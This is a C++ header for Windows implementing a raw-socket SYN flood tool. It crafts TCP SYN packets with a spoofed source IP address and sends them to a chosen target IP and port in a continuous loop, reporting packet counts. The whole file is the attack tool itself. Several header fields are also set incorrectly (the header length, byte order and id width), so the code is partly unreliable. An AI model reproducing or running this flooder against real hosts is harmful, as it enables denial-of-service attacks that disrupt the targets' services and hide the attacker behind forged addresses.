#pragma once
#ifndef RAW_SENDER_H
#define RAW_SENDER_H

#include <iostream>
#include <WinSock2.h>
#include <iphlpapi.h>
#include <thread>
#include <chrono>
#include <random>
#include <cstring>
#include <windows.h>
#include "packet.h"
#include <WS2tcpip.h>

#pragma comment(lib, "ws2_32.lib")
extern atomic<bool> is_sending;
class RawSender {
private:
	SOCKET raw_sock;
	struct sockaddr_in dest_addr;
	unsigned int spoofed_ip;

	struct ipHeader {
        unsigned char ip_version : 4;
        unsigned char ip_header_len : 4;
        unsigned char ip_tos;
        unsigned short ip_total_length;
        unsigned short ip_id;
        unsigned short ip_frag_offset;
        unsigned char ip_ttl;
        unsigned char ip_protocol;
        unsigned short ip_checksum;
        unsigned int ip_srcaddr;
        unsigned int ip_destaddr;
	};
    struct tcpHeader {
        unsigned short th_sport;
        unsigned short th_dport;
        unsigned int th_seq;
        unsigned int th_ack;
        unsigned char th_len : 4;
        unsigned char th_res : 4;
        unsigned char th_flags;
        unsigned short th_win;
        unsigned short th_sum;
        unsigned short th_urp;
    };
    unsigned short checksum(void* b, int len) {
        unsigned short* buf = (unsigned short*)b;
        unsigned int sum = 0;
        unsigned short result;
        for (sum = 0; len > 1; len -= 2) {
            sum += *buf++;
        }
        if (len == 1) {
            sum += *(unsigned char*)buf;
        }
        sum = (sum >> 16) + (sum & 0xFFFF);
        sum += (sum >> 16);
        result = ~sum;
        return result;

    }
public:
    RawSender(const string& target_ip, unsigned short target_port, const string& spoofed_ip_str) 
    {
        WSADATA wsaData;
        if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
            cerr << "WSAStartup epic fail! WSA error: " << WSAGetLastError() << endl;
            exit(1);
        }
        raw_sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
        if (raw_sock == INVALID_SOCKET) {
            cerr << "Socket creation failed with error: " << WSAGetLastError() << endl;
            throw runtime_error("Error Creating raw socket");
            exit(1);
        }
        int one = 1;
        if (setsockopt(raw_sock, IPPROTO_IP, IP_HDRINCL, (const char*)&one, sizeof(one)) < 0) {
            cerr << "Failed to set IP_HDRINCL. Error: " << WSAGetLastError() << endl;
            closesocket(raw_sock);
            exit(1);
        }
        memset(&dest_addr, 0, sizeof(dest_addr));
        dest_addr.sin_family = AF_INET;
        dest_addr.sin_port = htons(target_port);
        if (inet_pton(AF_INET, target_ip.c_str(), &(dest_addr.sin_addr)) != 1) {
            cerr << "inet_pton failed: invalid target IP." << endl;
            exit(1);
        }
        
        spoofed_ip = inet_addr(spoofed_ip_str.c_str());
    }
    ~RawSender() {
        closesocket(raw_sock);
        WSACleanup();
    }
    int send_syn_packet() {

        char packet[4096];
        struct ipHeader* ip = (struct ipHeader*)packet;
        ip->ip_version = 4;
        ip->ip_header_len = 4;  // 5 * 4 = 20 bytes
        ip->ip_tos = 0;
        ip->ip_total_length = sizeof(struct ipHeader) + sizeof(struct tcpHeader);  // IP header + TCP header
        ip->ip_id = htonl(54321);
        ip->ip_frag_offset = 0;
        ip->ip_ttl = 255;
        ip->ip_protocol = IPPROTO_TCP;
        ip->ip_checksum = 0;
        ip->ip_srcaddr = spoofed_ip;  // Spoofed IP address
        ip->ip_destaddr = dest_addr.sin_addr.s_addr;  // Real destination address
        ip->ip_checksum = checksum((unsigned short*)packet, ip->ip_total_length);  // Calculate checksum for IP header

        struct tcpHeader* tcp = (struct tcpHeader*)(packet + sizeof(struct ipHeader));
        tcp->th_sport = htons(12345);  // Random source port (change if needed)
        tcp->th_dport = dest_addr.sin_port;  // Destination port
        tcp->th_seq = 0;
        tcp->th_ack = 0;
        tcp->th_len = sizeof(tcpHeader) / 4;  // 5 * 4 = 20 bytes
        tcp->th_res = 0;
        tcp->th_flags = 0x02;  // Set SYN flag
        tcp->th_win = htons(64240);  // Window size
        tcp->th_sum = 0;  // Leave checksum 0 now, filled later by pseudo header
        tcp->th_urp = 0;

        struct pseudo_header {
            uint32_t source_address;
            uint32_t dest_address;
            uint8_t placeholder;
            uint8_t protocol;
            uint16_t tcp_length;
            struct tcpHeader tcp;
        };
        struct pseudo_header psh;
        psh.source_address = ip->ip_srcaddr;
        psh.dest_address = ip->ip_destaddr;
        psh.placeholder = 0;
        psh.protocol = IPPROTO_TCP;
        psh.tcp_length = htons(sizeof(struct tcpHeader));

        // Copy the TCP header into the pseudo header
        char pseudo_packet[sizeof(psh) + sizeof(tcpHeader)];
        memcpy(pseudo_packet, &psh, sizeof(psh));
        memcpy(pseudo_packet + sizeof(psh), tcp, sizeof(tcpHeader));
        // Calculate the checksum for TCP
        tcp->th_sum = checksum((unsigned short*)pseudo_packet, sizeof(pseudo_packet));


        // Send the packet
        
        
        int sent_bytes = sendto(raw_sock, packet, sizeof(ipHeader) + sizeof(tcpHeader), 0, (sockaddr*)&dest_addr, sizeof(dest_addr));
        if (sent_bytes == SOCKET_ERROR) {
            int error_code = WSAGetLastError();
            cerr << "Failed to send packet. WSA Error: " << error_code << endl;
            cerr << "Error description: ";
            switch (error_code) {
            case WSAEINVAL:
                cerr << "Invalid argument (e.g., socket or address issue)." << endl;
                break;
            case WSAENOTSOCK:
                cerr << "The descriptor is not a socket." << endl;
                break;
            default:
                cerr << "Unknown error." << endl;
                break;
            }
        }
        else {
            //cout << "\rPacket sent successfully, (Total Bytes sent: " << total_bytes << " bytes)";

            return sent_bytes;
        }
        return 0;
        //this_thread::sleep_for(chrono::milliseconds(100));
        
    }
    void start_sending() {
        int bytes_sent = 0;
        int packets_sent = 0;
        while (is_sending) {
            bytes_sent = send_syn_packet() + bytes_sent;
            cout << "\x1b[3F" << "Sending to IP: " << inet_ntoa(dest_addr.sin_addr) << " on port: " << ntohs(dest_addr.sin_port) << "        \n"
                << "Packet sent successfully, total bytes sent: " << bytes_sent << "         \n"
                << "Total # packets sent: " << packets_sent << "         \n" << flush;// << '\x1b[1B';
            packets_sent++;
        }
    }
};

#endif